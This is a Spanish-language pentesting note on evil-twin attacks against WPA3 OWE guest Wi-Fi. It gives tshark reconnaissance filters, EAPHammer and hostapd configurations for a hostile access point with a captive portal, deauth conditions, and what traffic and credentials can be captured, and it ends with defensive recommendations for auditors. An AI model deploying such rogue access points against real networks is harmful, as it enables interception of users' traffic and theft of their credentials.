---
tags:
  - Wi-Fi/WPA3
  - Wi-Fi/Evil-Twin
  - Pentesting/Explotacion
Descripción: "Montar un AP OWE que intercepte tráfico de invitados, con la configuración exacta de EAPHammer y hostapd, y qué evidencia produce para el informe"
Fecha de actualización: 2026-12-16
Nota previa: "[[08 - OWE - la arquitectura de Enhanced Open]]"
Nota siguiente: "[[10 - OWE en modo transición - el BSSID oculto]]"
Area: "[[WPA3.base|WPA3]]"
---

OWE es el único mecanismo de WPA3 contra el que el **evil twin clásico funciona sin ninguna adaptación**: no hay contraseña que no se sepa, no hay certificado que validar y no hay clave que firmar. <mark style="background: #FFB86CA6;">El atacante es un extremo legítimo del Diffie-Hellman y, por tanto, descifra el tráfico porque es suyo</mark>.

Eso convierte una red de invitados con Enhanced Open en un objetivo de interceptación completa, no de recuperación de credenciales.

# Reconocimiento

```shell-session
# ¿Qué BSSID hablan OWE?
$ tshark -r recon.pcapng -Y 'wlan.rsn.akms.type == 18' \
      -T fields -e wlan.bssid -e wlan.ssid -e wlan.rsn.capabilities.mfpr | sort -u

# ¿Qué grupo DH usan de verdad las asociaciones?
$ tshark -r recon.pcapng -Y 'wlan.ext_tag.owe_dh_parameter.group' -T fields \
      -e wlan.sa -e wlan.da -e wlan.ext_tag.owe_dh_parameter.group | sort -u

# ¿Hay un BSS abierto gemelo anunciado?
$ tshark -r recon.pcapng -T fields -e wlan.bssid \
      -e wlan.wfa.ie.owe.bssid -e wlan.wfa.ie.owe.ssid \
      -e wlan.wfa.ie.owe.channel_info -e wlan.wfa.ie.owe.band_info | sort -u
```

La ficha útil por BSSID:

| Campo | Qué decide |
| ----- | ---------- |
| AKM `18` presente | Es OWE |
| Grupo DH negociado | 19, 20 o 21 — y si el AP declara 20/21, mirar `owe_ptk_workaround` |
| `MFPR` | Debería ser `1`. Si no, hay deauth disponible contra los clientes |
| Elemento WFA OWE | Si está, existe un BSS **abierto** con el que convive → [[10 - OWE en modo transición - el BSSID oculto]] |
| Nº de clientes | Mide el valor del ataque; una red de invitados vacía no da nada |

<mark style="background: #ADCCFFA6;">El grupo DH no se anuncia en el beacon</mark>: aparece en las asociaciones reales, en el elemento *Diffie-Hellman Parameter*. Por eso el reconocimiento de OWE necesita ver al menos una asociación, no sólo beacons.

# Montar el AP: EAPHammer

`EAPHammer` **sí** soporta OWE —al contrario que SAE— y es la vía más corta. Las opciones de `--auth`, leídas de su propio código, son exactamente seis:

```text
open · wpa-psk · wpa-eap · owe · owe-transition · owe-psk
```

```shell-session
$ sudo ./eaphammer -i wlan1 --essid WiFi-Invitados --auth owe --channel 6 \
      --hostile-portal
```

> [!important]+ La mitad de la configuración de OWE no está en la CLI
> `EAPHammer` lee el resto de `settings/core/hostapd.ini`, y su sección `[owe]` lo dice literalmente: *"The following OWE configs can only set using this file"*. Esa sección fija:
>
> ```ini
> [owe]
> wpa_key_mgmt=OWE
> rsn_pairwise=CCMP
> wpa=2
> owe_ieee80211w=2
> ```
>
> <mark style="background: #FF5582A6;">Si se quiere cambiar el grupo DH, el PMF o cualquier otro parámetro de OWE, hay que editar ese fichero</mark>, no buscar una opción de línea de comandos que no existe. Es la causa más habitual de "la opción no hace nada" con esta herramienta.

El modo `owe-psk` es el más curioso de los seis: levanta OWE y PSK a la vez sobre el mismo SSID, lo que produce un AP que acepta clientes de los dos mundos. Útil cuando el reconocimiento no deja claro qué habla el parque de clientes.

# Montar el AP: hostapd a pelo

Cuando hace falta control fino —elegir grupo, forzar el *workaround*, instrumentar el log— se monta directamente:

```config
interface=wlan1
ssid=WiFi-Invitados
hw_mode=g
channel=6
wpa=2
wpa_key_mgmt=OWE
rsn_pairwise=CCMP
ieee80211w=2
owe_groups=19
```

```shell-session
$ sudo hostapd -dd hostapd-owe.conf 2>&1 | tee owe.log
```

El `-dd` es lo que convierte esto en evidencia. En el log aparecen, en orden, las líneas que documentan cada captura:

```text
OWE: Diffie-Hellman Parameter element
OWE: prk - hexdump(len=32): [REMOVED]
OWE: PMK - hexdump(len=32): [REMOVED]
OWE: PMKID - hexdump(len=16): ...
```

<mark style="background: #8000E1A6;">Ese `PMKID` es el identificador que permite demostrar, cliente por cliente, cuál se asoció al AP hostil</mark>, y es lo que se lleva al informe en vez de una captura de pantalla. Si en una reconexión aparece `OWE: Using PMKSA caching`, el cliente volvió sin rehacer el Diffie-Hellman: evidencia de que no sólo picó una vez.

# Ganar la competición de señal

Un AP OWE falso compite con el real por la misma clientela. Las tres palancas, por orden de eficacia:

| Palanca | Cómo | Coste |
| ------- | ---- | ----- |
| **Proximidad** | Acercarse físicamente a los clientes | Ninguno; es lo que mejor funciona |
| **Canal** | Operar en el mismo canal evita que el cliente oiga mejor al real | Ninguno |
| **Deauth**, sólo si `MFPR=0` | Expulsar al cliente del AP real | <mark style="background: #FF5582A6;">Ruidoso y detectable</mark> |

La tercera **no debería estar disponible**: OWE exige PMF. Si una captura muestra `MFPR=0` en un BSSID con AKM 18, eso es en sí mismo un hallazgo de configuración, antes que una oportunidad de ataque. Las alternativas con PMF activo están en [[02 - Forzar el handshake sin romper la red]].

# Qué se obtiene

Una vez el cliente está asociado al AP hostil, el ataque deja de ser de Wi-Fi:

```mermaid
graph LR
    A["Cliente asociado<br/>al AP OWE hostil"] --> B["DHCP + DNS controlados"]
    B --> C["Portal cautivo<br/>o proxy transparente"]
    B --> D["Resolución DNS dirigida"]
    C --> E["Credenciales de aplicación"]
    D --> F["Interceptación TLS<br/>(sólo con CA instalada)"]
    A --> G["Tráfico en claro:<br/>HTTP, DNS, mDNS, SMB"]
```

<mark style="background: #FFB8EBA6;">Lo que **no** se obtiene es TLS</mark>. Un AP hostil no rompe HTTPS: lo que recoge es el tráfico que ya iba en claro —HTTP residual, DNS, mDNS, descubrimiento SMB/NetBIOS, telemetría sin cifrar de dispositivos— y los metadatos (SNI, resoluciones DNS, patrones de tráfico). Es mucho, y es suficiente para un informe, pero prometer "credenciales de cualquier servicio" es falso. El desarrollo del MITM posterior está en [[04 - Evil twin y portales hostiles]].

# Lo que se recomienda

| Medida | Efecto real |
| ------ | ----------- |
| **Retirar el modo transición** | Elimina el BSS abierto gemelo, que es el eslabón más débil |
| `transition_disable=0x08` | Los clientes ya autenticados rechazan la red abierta |
| `owe_ptk_workaround=0` | Que P-384/P-521 no caigan a SHA-256 |
| **SAE-PK en vez de OWE** si se tolera una contraseña | Es lo único que autentica al AP → [[06 - SAE-PK y la red pública con contraseña conocida]] |
| WIPS con inventario de BSSID | `APSPOOF` sólo funciona con la lista de BSSID legítimos |

La cuarta es la recomendación de fondo, y conviene plantearla como lo que es: **OWE y la autenticación del AP son problemas distintos**, y OWE sólo resuelve uno.

> [!info]+ Fuentes de esta nota
> Las seis opciones de `--auth`, leídas de [`core/cli.py`](https://github.com/s0lst1c3/eaphammer/blob/master/core/cli.py) de EAPHammer (`choices=['open','wpa-psk','wpa-eap','owe','owe-transition','owe-psk']`), y los parámetros exclusivos del fichero, de [`settings/core/hostapd.ini`](https://github.com/s0lst1c3/eaphammer/blob/master/settings/core/hostapd.ini) del mismo repositorio, donde la sección `[owe]` declara *"The following OWE configs can only set using this file"*. Directivas `owe_groups`, `owe_ptk_workaround`, `ieee80211w` y bits de `transition_disable`, de [`hostapd/hostapd.conf`](https://github.com/sensepost/hostapd-mana/blob/2.12/hostapd/hostapd.conf) de hostap 2.12. Nombres de campo de `tshark` verificados en la [Display Filter Reference de `wlan`](https://www.wireshark.org/docs/dfref/w/wlan.html): `wlan.ext_tag.owe_dh_parameter.group`, `wlan.wfa.ie.owe.bssid`, `wlan.wfa.ie.owe.ssid`, `wlan.wfa.ie.owe.channel_info`, `wlan.wfa.ie.owe.band_info`.
